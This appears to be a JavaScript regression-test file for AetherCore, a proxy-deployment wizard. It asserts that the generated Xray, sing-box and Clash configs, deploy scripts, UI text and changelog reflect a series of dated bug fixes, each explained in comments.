// only the Xray side goes back to aes-128-gcm — a runtime-test call,
// not decided here.
const v20VmState = AC.defaultState();
v20VmState.serverIp = '203.0.113.10';
v20VmState.features.cert.type = 'selfsign';
v20VmState.selectedProtocols = ['xr-vmess-ws', 'sb-vmess-ws'];
v20VmState.protoConfig = {
  'xr-vmess-ws': { port: 2053, uuid: AC.uuid(), path: '/vmws' },
  'sb-vmess-ws': { port: 2054, uuid: AC.uuid(), path: '/sbvm' }
};
const v20XrIn = AC.getProto('xr-vmess-ws').buildInbound(v20VmState.protoConfig['xr-vmess-ws'], v20VmState);
assert.strictEqual(v20XrIn.settings.clients[0].security, 'auto', 'XR-VMess-WS inbound client must declare security auto (Grok fix)');
assert.strictEqual(v20XrIn.settings.clients[0].level, 0, 'XR-VMess-WS inbound client level must be 0');
assert.strictEqual(v20XrIn.settings.disableInsecureEncryption, false, 'XR-VMess-WS inbound must keep disableInsecureEncryption false');
for (const id of v20VmState.selectedProtocols) {
  const expectScy = id === 'xr-vmess-ws' ? 'aes-128-gcm' : 'auto'; // v20.6: XR reverted (Throne EOF under auto), SB stays auto (works)
  const vmLink = JSON.parse(AC.base64Decode(AC.getProto(id).buildLink(v20VmState.protoConfig[id], v20VmState).slice(8)));
  assert.strictEqual(vmLink.scy, expectScy, `${id} vmess:// link scy must be ${expectScy}, got ${vmLink.scy}`);
  assert.strictEqual(vmLink.allowInsecure, true, `${id} vmess:// link must keep allowInsecure true under self-signed`);
  assert.ok(!('insecure' in vmLink), `${id} vmess:// link must not carry the extra insecure field (v20)`);
  const vmClash = AC.getProto(id).buildClash(v20VmState.protoConfig[id], v20VmState);
  assert.strictEqual(vmClash.cipher, expectScy, `${id} Clash cipher must be ${expectScy}, got ${vmClash.cipher}`);
  const vmSb = AC.getProto(id).buildSingboxClient(v20VmState.protoConfig[id], v20VmState);
  assert.strictEqual(vmSb.security, expectScy, `${id} sing-box security must be ${expectScy}, got ${vmSb.security}`);
}

// §28 (v20.1): Clash VLESS entries must carry the VLESS Encryption key
// when ML-KEM-768 is on, and omit it when off. 2026-12-11 real-machine
// retest (ML-KEM on): Throne/V2rayN/sing-box all passed, Clash timed out
// exactly the 4 Xray VLESS nodes whose server inbounds require decryption
// (__XR_VLESS_DEC__) — the vless:// links carry ?encryption=__XR_VLESS_ENC__
// but buildClash never wrote an encryption field, so mihomo dialled a
// plain VLESS node into an encryption-required inbound. The ENC string
// itself comes from `xray vlessenc` and mihomo 1.19.14+ accepts it verbatim
// (mlkem768x25519plus...); the Clash YAML generator already skips
// undefined fields, so encryption is undefined (omitted) when ML-KEM is off.
const v201State = AC.defaultState();
v201State.serverIp = '203.0.113.10';
v201State.features.cert.type = 'selfsign';
v201State.selectedProtocols = ['xr-vless-reality', 'xr-xhttp-reality', 'xr-xhttp-tls', 'xr-xhttp-udp'];
v201State.protoConfig = {
  'xr-vless-reality': { port: 443, sni: 'www.apple.com', shortId: '0123456789abcdef' },
  'xr-xhttp-reality': { port: 20443, sni: 'www.apple.com', shortId: '0123456789abcdef', path: '/xhttp-r' },
  'xr-xhttp-tls': { port: 8444, sni: 'www.cloudflare.com', path: '/xhttp' },
  'xr-xhttp-udp': { port: 21443, sni: 'www.cloudflare.com', path: '/xhttp-udp' }
};
v201State.mlkem768 = true;
for (const id of v201State.selectedProtocols) {
  const clash = AC.getProto(id).buildClash(v201State.protoConfig[id], v201State);
  assert.strictEqual(clash.encryption, '__XR_VLESS_ENC__', `${id} Clash must carry encryption __XR_VLESS_ENC__ when ML-KEM is on, got ${clash.encryption}`);
}
v201State.mlkem768 = false;
for (const id of v201State.selectedProtocols) {
  const clash = AC.getProto(id).buildClash(v201State.protoConfig[id], v201State);
  assert.ok(!('encryption' in clash) || clash.encryption === undefined, `${id} Clash must not carry an encryption field when ML-KEM is off`);
}

// §29 (v20.2): a re-run deploy must restart services, not just ensure
// they are enabled. 2026-12-11 real-machine retest (ML-KEM on): the
// 18:21 redeploy rewrote xray.json (18:21:36) but ac-xray was still the
// 18:11:56 process from the previous ML-KEM-off install, so the running
// config had decryption "none" while the new links carried the ML-KEM
// encryption key — the server rejected every handshake of the 4 VLESS
// nodes with `invalid request version`. Root cause: start_service used
// `systemctl enable --now`, which is a no-op on an already-active unit.
// `systemctl restart` starts a stopped unit and restarts a running one,
// so it covers both a fresh install and a re-run; `enable` (without
// --now) keeps the boot persistence. All six start_service callers
// (ac-xray, ac-singbox, ac-sub, ac-argo x2, ac-warp-watchdog) share the
// one function, so the fix lands everywhere at once. Manual
// `systemctl restart ac-xray` was verified live the same evening:
// Throne 7 visible rows all passed, Clash 15/16 (only Any-Reality
// Timeout, the known mihomo limitation).
const v202State = AC.defaultState();
v202State.serverIp = '203.0.113.10';
v202State.features.cert.type = 'selfsign';
v202State.selectedProtocols = ['xr-vless-reality', 'sb-vless-reality'];
v202State.protoConfig = {
  'xr-vless-reality': { port: 443, sni: 'www.apple.com', shortId: '0123456789abcdef' },
  'sb-vless-reality': { port: 10443, sni: 'www.cloudflare.com', shortId: '0123456789abcdef' }
};
const v202Sh = AC.generators.bash.generate(v202State);
assert.ok(v202Sh.includes('systemctl restart "$svc"'), 'start_service must restart the service so a re-run deploy applies the new config');
assert.ok(!v202Sh.includes('enable --now'), 'start_service must not use enable --now, which is a no-op on an already-running service');
const v202Changelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v202Changelog.slice(v202Changelog.indexOf('## [Unreleased]'), v202Changelog.indexOf('## [1.4.4]')).includes('重部署必须重启服务 (v20.2)'), 'Unreleased section must record the v20.2 redeploy-restart fix');

// §30 (v20.3): fixed Argo must show the exact Cloudflare Service URL to copy.
// 2026-12-11 live fixed-Argo setup: the wizard only showed the local reverse-proxy
// port (8880), so it was unclear whether the Zero Trust Service URL should be http
// or https. The carrier strips TLS server-side and listens plaintext, so the only
// correct value is http://127.0.0.1:<port>; https makes cloudflared TLS-handshake a
// plaintext listener and fail.
const v203Html = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
assert.ok(v203Html.includes('id="f-argo-service-url"'), 'fixed Argo section must have the Service URL field');
assert.ok(v203Html.includes('http://127.0.0.1:8880'), 'Service URL must default to http://127.0.0.1:<carrier port>, never https');
assert.ok(v203Html.includes('id="btn-copy-argo-url"'), 'Service URL must have a copy button');
assert.ok(v203Html.includes('?v=1.5.37'), 'cache stamp must be 1.5.37 after the v20.12 rebase');
const v203Ui = fs.readFileSync(path.join(ROOT, 'web/js/ui.js'), 'utf8');
assert.ok(v203Ui.includes("setVal('f-argo-service-url', 'http://127.0.0.1:'"), 'form fill must sync the Service URL with the Argo port');
assert.ok(v203Ui.includes("urlInp.value = 'http://127.0.0.1:' + syncedPort"), 'carrier switch must sync the Service URL with the new port');
const v203App = fs.readFileSync(path.join(ROOT, 'web/js/app.js'), 'utf8');
assert.ok(v203App.includes('btn-copy-argo-url'), 'copy button must be wired to copyText');
const v203Changelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v203Changelog.slice(v203Changelog.indexOf('## [Unreleased]'), v203Changelog.indexOf('## [1.4.4]')).includes('固定隧道 Service URL 直接给出来复制 (v20.3)'), 'Unreleased section must record the v20.3 Service URL fix');

// §31 (v20.3): subscription self-check must retry, not warn on every deploy.
// 2026-12-11 live deploys: the check fired ~1 ms after ac-sub reported active,
// before its port started listening, so it warned `connection refused` on every
// deploy while the subscription itself worked fine in all three clients.
const v203SubState = AC.defaultState();
v203SubState.serverIp = '203.0.113.10';
v203SubState.features.cert.type = 'selfsign';
v203SubState.selectedProtocols = ['xr-vless-reality'];
v203SubState.protoConfig = { 'xr-vless-reality': { port: 443, sni: 'www.apple.com', shortId: '0123456789abcdef' } };
const v203SubSh = AC.generators.bash.generate(v203SubState);
assert.ok(v203SubSh.includes('for _i in 1 2 3 4 5 6; do'), 'subscription self-check must retry the curl instead of firing once');
assert.ok(v203SubSh.includes('SUB_OK=1'), 'self-check must record success across retries');
assert.ok(!v203SubSh.includes('curl -fsSk "${SUB_SCHEME}://127.0.0.1:${SUB_PORT}/${SUB_TOKEN}/base64" -o /dev/null && log_info'), 'self-check must not be the old single curl that always loses the startup race');
const v203SubChangelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v203SubChangelog.slice(v203SubChangelog.indexOf('## [Unreleased]'), v203SubChangelog.indexOf('## [1.4.4]')).includes('订阅自检改重试 (v20.3)'), 'Unreleased section must record the v20.3 subscription self-check retry');

// §32 (v20.3): cert reuse must compare the STORED domain, not the one just written.
// 2026-12-11 live own-domain test: setup_certs wrote the new acme_domain into
// cert_domain and then compared cert_domain against acme_domain, so that half of
// the reuse check could never fail on a domain switch. -checkhost still guards
// the domain (an sslip cert cannot pass it for a new domain), but the comparison
// must read the stored value before overwriting it.
const v203CertState = AC.defaultState();
v203CertState.serverIp = '192.3.247.22';
v203CertState.domain = 'zx.wenxiang04.dpdns.org';
v203CertState.features.cert.type = 'acme';
v203CertState.features.cert.provider = 'http';
v203CertState.selectedProtocols = ['xr-vless-reality'];
v203CertState.protoConfig = { 'xr-vless-reality': { port: 443, sni: 'www.apple.com', shortId: '0123456789abcdef' } };
const v203CertSh = AC.generators.bash.generate(v203CertState);
assert.ok(v203CertSh.includes('local stored_domain="$(cat "${AC_DIR}/cert_domain"'), 'setup_certs must read the stored domain before overwriting it');
assert.ok(v203CertSh.includes('[ "$stored_domain" = "$acme_domain" ]'), 'reuse check must compare the stored domain against the requested domain');
assert.ok(v203CertSh.indexOf('stored_domain="$(cat') < v203CertSh.indexOf('echo "$acme_domain" > "${AC_DIR}/cert_domain"'), 'stored domain must be read before the new domain is written');
assert.ok(!v203CertSh.includes('[ "$(cat "${AC_DIR}/cert_domain" 2>/dev/null)" = "$acme_domain" ]'), 'reuse check must not compare cert_domain against itself after overwriting it');
const v203CertChangelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v203CertChangelog.slice(v203CertChangelog.indexOf('## [Unreleased]'), v203CertChangelog.indexOf('## [1.4.4]')).includes('证书复用先读旧域名 (v20.3)'), 'Unreleased section must record the v20.3 cert reuse fix');

// §33 (v20.3): -checkhost must not be used as a bare condition.
// 2026-12-11 live own-domain test: the verified acme command ran, wrote
// cert_domain=zx.wenxiang04.dpdns.org, but the sslip cert stayed on disk and
// the deploy printed "Reusing existing valid certificate" and completed.
// Root cause: `openssl x509 -checkhost` prints the verdict but exits 0
// whether the hostname matches or not (verified on OpenSSL 3.0.13), so as an
// `&&` condition it can never fail the reuse check — the domain guard was
// dead in two ways (vacuous comparison + -checkhost exit code). The check
// must grep -checkhost's output for the positive verdict instead.
assert.ok(v203CertSh.includes('-checkhost "$acme_domain" 2>/dev/null | grep -q "does match certificate"'), 'acme reuse check must grep -checkhost output for the positive verdict');
assert.ok(!v203CertSh.includes('-checkhost "$acme_domain" 2>/dev/null &&'), 'acme reuse check must not use bare -checkhost as a condition');
const v203SelfState = AC.defaultState();
v203SelfState.serverIp = '192.3.247.22';
v203SelfState.features.cert.type = 'selfsign';
v203SelfState.selectedProtocols = ['sb-hysteria2'];
const v203SelfSh = AC.generators.bash.generate(v203SelfState);
assert.ok(v203SelfSh.includes('-checkhost \'www.cloudflare.com\' 2>/dev/null | grep -q "does match certificate"'), 'self-signed reuse check must grep -checkhost output for the positive verdict');
assert.ok(!v203SelfSh.includes('-checkhost \'www.cloudflare.com\' 2>/dev/null &&'), 'self-signed reuse check must not use bare -checkhost as a condition');
const v203CheckhostChangelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v203CheckhostChangelog.slice(v203CheckhostChangelog.indexOf('## [Unreleased]'), v203CheckhostChangelog.indexOf('## [1.4.4]')).includes('证书复用 -checkhost 改 grep 判据 (v20.3)'), 'Unreleased section must record the v20.3 -checkhost fix');

// §34 (v20.3): Gemini + Google/Play WARP domain lists must be filled from vx.
// 2026-12-11: Pan's vx lists for these two groups were built up by long
// testing — Gemini 19 domains, Google/Play 26 suffixes + keywords. AetherCore
// had only 10 Gemini and 11 Google domains, so Play Store downloads could
// stall halfway (missing gvt*/ggpht/firebase endpoints). The lists are now
// merged: Gemini 20 (vx 19 + aistudio.google.com, which only AetherCore had),
// Google/Play 30 suffixes + keywords gvt, 1e100. vx's Google IP CIDR ranges
// are not carried over: AetherCore WARP rules are domain-based.
const v203WarpRules = AC.features.warp.collectRules({ mode: 'selective', apps: ['gemini', 'google'], customDomains: '' });
for (const d of ['geller-pa.googleapis.com', 'proactivebackend-pa.googleapis.com', 'robinfrontend-pa.googleapis.com', 'webchannel-robinfrontend-pa.googleapis.com', 'alkalicore-pa.clients6.google.com', 'firebaseinstallations.googleapis.com', 'accounts.google.com', 'oauth2.googleapis.com', 'googleusercontent.com', 'gstatic.com']) {
  assert.ok(v203WarpRules.domains.includes(d), `Gemini WARP list must include ${d} (from vx)`);
}
assert.ok(v203WarpRules.domains.includes('aistudio.google.com'), 'Gemini WARP list must keep aistudio.google.com (AetherCore-only)');
for (const d of ['ggpht.cn', 'gvt0.com', 'gvt1.com', 'gvt9.com', 'appspot.com', 'firebaseio.com', 'firebaseapp.com', 'web.app', 'app-measurement.com', 'crashlytics.com', 'widevine.com', '1e100.net']) {
  assert.ok(v203WarpRules.domains.includes(d), `Google/Play WARP list must include ${d} (from vx)`);
}
assert.ok(v203WarpRules.keywords.includes('gvt'), 'Google/Play WARP keywords must include gvt (from vx)');
assert.ok(v203WarpRules.keywords.includes('1e100'), 'Google/Play WARP keywords must include 1e100 (from vx)');
assert.equal(AC.features.warp.APP_RULES.gemini.domains.length, 20, 'Gemini WARP list must be 20 domains after the vx merge');
assert.equal(AC.features.warp.APP_RULES.google.domains.length, 30, 'Google/Play WARP list must be 30 domains after the vx merge');
// The merged lists must reach the generated server configs, not just collectRules.
const v203WarpState = AC.defaultState();
v203WarpState.serverIp = '192.3.247.22';
v203WarpState.selectedProtocols = ['xr-vless-reality', 'sb-hysteria2'];
v203WarpState.features.warp.enabled = true;
v203WarpState.features.warp.mode = 'selective';
v203WarpState.features.warp.apps = ['gemini', 'google'];
const v203WarpXr = AC.generators.bash.buildXrayServerConfig(v203WarpState);
assert.ok(v203WarpXr.routing.rules.some((r) => r.outboundTag === 'warp' && r.domain && r.domain.includes('domain:gvt1.com')), 'Xray WARP rule must include the vx Google/Play domains');
const v203WarpSb = AC.generators.bash.buildSingboxServerConfig(v203WarpState);
assert.ok(v203WarpSb.route.rules.some((r) => r.outbound === 'warp-out' && r.domain_suffix && r.domain_suffix.includes('geller-pa.googleapis.com')), 'sing-box WARP rule must include the vx Gemini domains');
const v203WarpChangelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v203WarpChangelog.slice(v203WarpChangelog.indexOf('## [Unreleased]'), v203WarpChangelog.indexOf('## [1.4.4]')).includes('Gemini 与 Google/Play 分流域名按 vx 补满 (v20.3)'), 'Unreleased section must record the v20.3 WARP domain merge');

// §35 (v20.3): the last deploy command must be saved on the server and
// retrievable with `aether cmd`, so a config change months later does not
// depend on shell history or a note the user kept. 2026-12-12 00:01 Taipei:
// Pan asked how he could possibly remember the command he ran months ago —
// the wizard keeps no state (only ac-theme in localStorage), so reopening it
// is blank. install.sh writes the full one-line command (AC_CFG + fetch) to
// /etc/aethercore/last_command.txt (600, same as the other secrets there) on
// every deploy; `aether cmd` prints it; `aether del` wipes /etc/aethercore so
// the saved command goes with it, which is correct — there is nothing to
// restore after a full wipe. The saved command is a working redeploy line:
// the AC_CFG is what the wizard's reverse import reads, and the curl fetch
// matches the default dlTool.
const v203InstallSh = fs.readFileSync(path.join(ROOT, 'install.sh'), 'utf8');
assert.ok(v203InstallSh.includes("last_command.txt"), 'install.sh must save the deploy command to last_command.txt');
assert.ok(v203InstallSh.includes("AC_CFG='${AC_CFG}'"), 'install.sh must save the AC_CFG in the stored command');
assert.ok(v203InstallSh.includes('chmod 600 "${AC_DIR}/last_command.txt"'), 'last_command.txt must be 600 (it carries the subscription token inside AC_CFG)');
const v203AetherCli = fs.readFileSync(path.join(ROOT, 'server/aether-cli.sh'), 'utf8');
assert.ok(v203AetherCli.includes('show_cmd()'), 'aether CLI must define show_cmd');
assert.ok(v203AetherCli.includes('cmd)     show_cmd ;;'), 'aether CLI must route `cmd` to show_cmd');
assert.ok(v203AetherCli.includes('aether cmd'), 'aether CLI help must list aether cmd');
const v203IndexHtml = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
assert.ok(v203IndexHtml.includes('aether cmd'), 'Step 5 ops list must include aether cmd');
const v203Readme = fs.readFileSync(path.join(ROOT, 'README.md'), 'utf8');
assert.ok(v203Readme.includes('aether cmd'), 'README ops list must include aether cmd');
const v203CmdChangelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
assert.ok(v203CmdChangelog.slice(v203CmdChangelog.indexOf('## [Unreleased]'), v203CmdChangelog.indexOf('## [1.4.4]')).includes('部署命令存服务器上，`aether cmd` 随时调出来 (v20.3)'), 'Unreleased section must record the v20.3 aether cmd item');

// §36 (v20.3): Step-5 shortcut buttons must cover update / sub-reset /
// restart — the three ops the CLI already implements but the wizard could
// not generate a one-liner for, because cmdline.js whitelisted only six
// shortcuts and the row only had six chips. 2026-12-12 00:24 Taipei: Pan
// said "尾巴你来搞定" for the open tails list.
for (const sc of ['update', 'sub-reset', 'restart']) {
  assert.ok(v203IndexHtml.includes('data-sc="' + sc + '"'), `Shortcut row must have a ${sc} chip`);
  const scState = AC.defaultState(); scState.shortcut = sc;
  assert.ok(AC.generators.cmdline.generate(scState).endsWith(' ' + sc), `Shortcut ${sc} must be emitted in the one-liner`);
}
const v203CmdlineSrc = fs.readFileSync(path.join(ROOT, 'web/js/generators/cmdline.js'), 'utf8');
assert.ok(v203CmdlineSrc.includes("'update', 'sub-reset', 'restart'"), 'allowedShortcuts must include update, sub-reset, restart');
// §37 (v20.3): the CDN preset name must stop promising CDN routing, and
// the rail must show the IP-priority choice without wrapping. The preset
// was "有域名 · Cloudflare CDN 优选" although the preferred IP only lands
// on the Argo node since v15 — and the preset does not even enable Argo.
// The rail "系统调优" value (BBR 开 · SWAP 开 · ML-KEM 关 · 防火墙 开)
// wrapped to two lines in the 310px rail, so the separators are dropped.
const v203StateSrc = fs.readFileSync(path.join(ROOT, 'web/js/state.js'), 'utf8');
assert.ok(v203StateSrc.includes("name: '有域名 · Argo 优选 IP'"), 'CDN preset must be renamed Argo 优选 IP');
assert.ok(v203IndexHtml.includes('有域名 · Argo 优选 IP'), 'Preset head must show the renamed preset');
assert.ok(v203IndexHtml.includes('Argo 优选 IP 或域名（Argo 节点客户端连接入口）'), 'Step-1 field label must say the preferred IP feeds the Argo node');
assert.ok(v203IndexHtml.includes('<span class="rail-k">优选 IP</span>'), 'Rail label must be 优选 IP, not CDN 优选');
for (const src of [v203StateSrc, v203IndexHtml, fs.readFileSync(path.join(ROOT, 'web/js/validator.js'), 'utf8')]) {
  assert.ok(!src.includes('CDN 优选') && !src.includes('Cloudflare CDN'), 'No web source may still promise CDN routing by name');
}
assert.ok(v203IndexHtml.includes('id="rail-ipmode"'), 'Rail must have an IP-priority row');
assert.ok(v14RailSrc.includes("setT('rail-ipmode'"), 'Rail.render must set rail-ipmode');
assert.ok(v14RailSrc.includes("s.ipMode === 'v4' ? '强制 IPv4'"), 'Rail IP-priority must show the three ipMode values');
assert.ok(!v14RailSrc.includes("' · SWAP '"), 'Rail switches value must not use · separators (it wrapped in the 310px rail)');
// §38 (v20.3): the sidebar error box title and the subscription token.
// "配置冲突" was wrong for most errors (no protocol selected, bad UUID,
// missing domain are not conflicts); it is now "配置有误". The
// subscription server rate-limits per client IP (60/min, 429) so a leaked
// token URL cannot be hammered or guessed at full speed, checked before
// the token so guessing is throttled too. The stale "96-bit token"
// comment is fixed to 192-bit, and the initial and reset tokens are both
// 48 hex chars — the earlier "length differs" tail did not hold.
assert.ok(v14RailSrc.includes('配置有误（需修正）'), 'Sidebar error box must be titled 配置有误');
assert.ok(!v14RailSrc.includes('配置冲突（需修正）'), 'Sidebar error box must no longer say 配置冲突');
const v203SubSrvSrc = fs.readFileSync(path.join(ROOT, 'web/js/generators/sub-server.js'), 'utf8');
assert.ok(v203SubSrvSrc.includes('_rate_ok'), 'Sub server must rate-limit per client IP');
assert.ok(v203SubSrvSrc.includes('429'), 'Sub server must answer 429 past the rate limit');
assert.ok(v203SubSrvSrc.includes('60 per minute'), 'Sub server must document the 60/min rate limit');
assert.ok(v203SubSrvSrc.includes('192-bit random token'), 'Sub server comment must say 192-bit, not 96-bit');
assert.ok(!v203SubSrvSrc.includes('96-bit'), 'Sub server must not still claim a 96-bit token');
assert.equal(AC.randomHex(48).length, 48, 'Initial subscription token must be 48 hex chars');
assert.ok(v203AetherCli.includes('openssl rand -hex 24'), 'sub-reset must generate a 48-hex-char token too');
const v203TailsChangelog = fs.readFileSync(path.join(ROOT, 'CHANGELOG.md'), 'utf8');
const v203Unreleased = v203TailsChangelog.slice(v203TailsChangelog.indexOf('## [Unreleased]'), v203TailsChangelog.indexOf('## [1.4.4]'));
for (const item of ['第 5 步快捷按钮补齐 update / sub-reset / restart (v20.3)', 'CDN 预设改名 Argo 优选 IP (v20.3)', '汇总栏加 IP 优先一行；系统调优行不再换行 (v20.3)', '侧栏红框改名“配置有误”；订阅服务按 IP 限速 (v20.3)', 'sing-box Reality 公钥派生去掉不存在的 --private-key 尝试 (v20.3)']) {
  assert.ok(v203Unreleased.includes(item), `Unreleased section must record the v20.3 tails item: ${item}`);
}
// §39 (v20.3): sing-box Reality public keys must be derived with
// `xray x25519 -i`, never with a sing-box --private-key flag that does
// not exist. Checked 2026-12-12 against sing-box docs and third-party
// guides: `generate reality-keypair` only generates a fresh pair; the
// documented recompute path is `xray x25519 -i`. The old sing-box
// attempt always failed silently and the xray fallback did the work.
const v203BashSrc = fs.readFileSync(path.join(ROOT, 'web/js/generators/bash.js'), 'utf8');
assert.ok(!v203BashSrc.includes('reality-keypair --private-key'), 'Deploy script must not try the nonexistent sing-box --private-key flag');
assert.ok(v203BashSrc.includes('xray x25519 -i "$SB_REALITY_PRIV"'), 'Deploy script must derive the sing-box Reality public key with xray x25519 -i');
const v203ApplyCfg = fs.readFileSync(path.join(ROOT, 'server/apply_cfg.py'), 'utf8');
assert.ok(!v203ApplyCfg.includes('"--private-key", "-"'), 'apply_cfg.py must not invoke the nonexistent sing-box --private-key flag');
assert.ok(v203ApplyCfg.includes('["x25519", "-i", priv]'), 'apply_cfg.py must derive Reality public keys with xray x25519 -i');
// §40 (v20.3): the generated sing-box client subscription must carry an
// explicit default_domain_resolver, or sing-box 1.14 refuses to init any
// domain-addressed outbound ("missing domain resolver for domain server
// address", seen 2026-12-12 on sing-box desktop 1.14.9 importing a config
// whose Naive outbound serves the cert domain). Reproduced locally with
// the real 1.14.9 binary: the full config fails without this line and
// passes with it. 'local' is the direct DoH resolver (no detour), so
// resolving an outbound's server never depends on another outbound.
// independent_cache is dropped: deprecated in 1.14, removed in 1.16.
const v203SbSubSrc = fs.readFileSync(path.join(ROOT, 'web/js/generators/singbox-sub.js'), 'utf8');
assert.ok(v203SbSubSrc.includes("default_domain_resolver: 'local'"), 'sing-box subscription generator must set route.default_domain_resolver to local');
assert.ok(!v203SbSubSrc.includes('independent_cache'), 'sing-box subscription generator must not emit the deprecated independent_cache field');
const v203SbSubState = AC.defaultState();
v203SbSubState.serverIp = '203.0.113.10'; v203SbSubState.domain = 'node.example.com';
v203SbSubState.features.cert.type = 'acme';
v203SbSubState.selectedProtocols = ['xr-vless-reality', 'sb-naive'];
v203SbSubState.protoConfig = {
  'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'abcd1234' },
  'sb-naive': { port: 12443, username: 'aether', password: 'testpassword1' }
};
const v203SbSubJson = JSON.parse(AC.generators.singboxSub.generate(v203SbSubState));
assert.strictEqual(v203SbSubJson.route.default_domain_resolver, 'local', 'Generated sing-box subscription must set route.default_domain_resolver to local');
assert.ok(!('independent_cache' in v203SbSubJson.dns), 'Generated sing-box subscription must not contain dns.independent_cache');
assert.ok(v203SbSubJson.outbounds.some(function(o) { return o.type === 'naive' && o.server === 'node.example.com'; }), 'Generated sing-box subscription must still include the domain-addressed Naive outbound this fix is for');
assert.ok(v203Unreleased.includes('sing-box 订阅加 default_domain_resolver，修 1.14 桌面导入失败 (v20.3)'), 'Unreleased section must record the v20.3 sing-box default_domain_resolver item');

// §41 (v20.3): gRPC is no longer offered as an Argo carrier. 2026-12-12 01:25
// Taipei live test: XR-gRPC as fixed Argo bearer failed on all three clients
// (Throne `v2ray-grpc: unexpected status: 502 Bad Gateway`, Clash Timeout,
// V2rayN -1 skip) while the CF gRPC toggle was ON, the tunnel was Healthy and
// the port (2083) was right. Research (CF docs, cloudflared #1641, Xray guide,
// NetBird) confirmed it is a known hard problem: cloudflared speaks HTTP/1.1
// to the origin by default, gRPC needs HTTP/2, http2Origin is silently ignored
// on an http:// service, and the docs say public-hostname Tunnel gRPC is not
// currently supported. Decision: drop gRPC as a bearer, keep it as a direct
// TLS node; four Argo carriers remain (SB-VMess-WS, XR-VMess-WS, XR-VLESS-WS,
// XR-XHTTP-TLS). The wizard must not offer it, and no UI text may list it
// as an Argo option any more.
const v203GrpcGone = AC.getProto('xr-vless-grpc');
assert.equal(v203GrpcGone.supportsArgo, false, 'gRPC must not be an Argo carrier');
assert.ok(!v203GrpcGone.description.includes('Argo'), 'gRPC card must not mention Argo any more');
assert.ok(!JSON.stringify(v203GrpcGone.tags).includes('Argo'), 'gRPC tags must not mention Argo any more');
const v203Index = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
assert.ok(v203Index.includes('固定隧道（自有域名 + Token · 支持 WS / XHTTP）'), 'fixed tunnel label must list only WS / XHTTP');
assert.ok(!v203Index.includes('支持 WS / XHTTP / gRPC'), 'fixed tunnel label must not list gRPC any more');
assert.ok(!v203Ui.includes('XHTTP / gRPC') && !v203Ui.includes('XHTTP 与 gRPC'), 'Argo hints must not list gRPC as a carrier any more');
assert.ok(v203Unreleased.includes('gRPC 不再作为 Argo 承载 (v20.3)'), 'Unreleased section must record the v20.3 gRPC removal item');

// §42 (v20.3): Any-Reality leaves the Clash subscription but stays in the
// single-node links. 2026-12-12 02:08 Taipei live test: both remaining Argo
// bearers passed (XR-VLESS-WS-Argo-Fixed Clash 216, XR-VMess-WS-Argo-Fixed
// Clash 256 / Throne 224), and Any-Reality timed out in Clash both rounds
// while passing in Throne at 296ms. Root cause is upstream mihomo: its
// anytls outbound has no reality-opts field, so the public-key/short-id
// the generator wrote were ignored and the plain AnyTLS handshake against
// the Reality server timed out. Decision: drop it from the Clash YAML
// only (delete buildClash, like Naive); the anytls:// link stays, so
// Throne/V2rayN/sing-box keep using it, and three Reality nodes remain
// that work in every client (XR-Reality, XR-XHTTP-Reality, SB-Reality).
const v203AnyState = AC.defaultState();
v203AnyState.serverIp = '203.0.113.10';
v203AnyState.selectedProtocols = ['sb-any-reality', 'xr-vless-reality', 'sb-anytls'];
const v203AnyClashYaml = AC.generators.clash.generate(v203AnyState);
assert.ok(!v203AnyClashYaml.includes('Any-Reality'), 'Clash YAML must not list Any-Reality any more');
assert.ok(v203AnyClashYaml.includes('Aether-XR-Reality'), 'Clash YAML must still list the other Reality nodes');
const v203AnyLinks = AC.generators.nodeLinks.generate(v203AnyState);
const v203AnyLink = v203AnyLinks.find((n) => n.id === 'sb-any-reality');
assert.ok(v203AnyLink && v203AnyLink.link.includes('anytls://') && v203AnyLink.link.includes('security=reality'), 'single-node links must still carry the Any-Reality link');
assert.ok(typeof AC.getProto('sb-any-reality').buildSingboxClient === 'function', 'Any-Reality must stay in the sing-box subscription');
assert.ok(v203Unreleased.includes('Any-Reality 不再进 Clash 订阅 (v20.3)'), 'Unreleased section must record the v20.3 Any-Reality removal item');

// §43 (v20.4): the two Argo validator messages must not list gRPC any more.
// 2026-12-12 02:43 Taipei live click-through (browser): the v20.3 wizard passed
// every required check, but with Argo on and no WS carrier selected the validator
// still said "（VMess+WS / VLESS+WS / XHTTP / gRPC）", and the temp-tunnel message
// still said "当前所选 XHTTP / gRPC 不支持临时 Argo". Both are leftovers of the
// v20.3 gRPC removal (§41): gRPC is no longer an Argo carrier, so it cannot be
// the missing one and cannot be the one that fails the temp tunnel.
const v204Validator = fs.readFileSync(path.join(ROOT, 'web/js/validator.js'), 'utf8');
assert.ok(v204Validator.includes('但第 2 步未选择任何支持 Argo 的协议（VMess+WS / VLESS+WS / XHTTP）。'), 'validator must list only VMess+WS / VLESS+WS / XHTTP as Argo carriers');
assert.ok(!v204Validator.includes('XHTTP / gRPC'), 'validator must not list gRPC as an Argo carrier any more');
assert.ok(v204Validator.includes('当前所选 XHTTP 不支持临时 Argo'), 'temp-tunnel message must name only XHTTP');
assert.ok(v203Unreleased.includes('Argo 校验文案去掉 gRPC (v20.4)'), 'Unreleased section must record the v20.4 validator wording item');

// §44 (v20.4): reverse import must restore the LAST AC_CFG pasted, not the
// first. 2026-12-12 03:02–03:21 Taipei: pasting the tail of `history` (three
// AC_CFG lines, oldest first) restored the oldest deployment — 16 protocols,
// SB-VMess-WS :8880, sslip cert — while the newest one (18 protocols,
// XR-VMess-WS :2053) was ignored, because importCommand took the first
// regex match. The shell history is append-only, so a paste always carries
// the old lines along; the only sane rule is last-one-wins.
const v204AllProtos = AC.protocols.map((p) => p.id);
const v204OldState = AC.defaultState();
v204OldState.serverIp = '192.3.247.22';
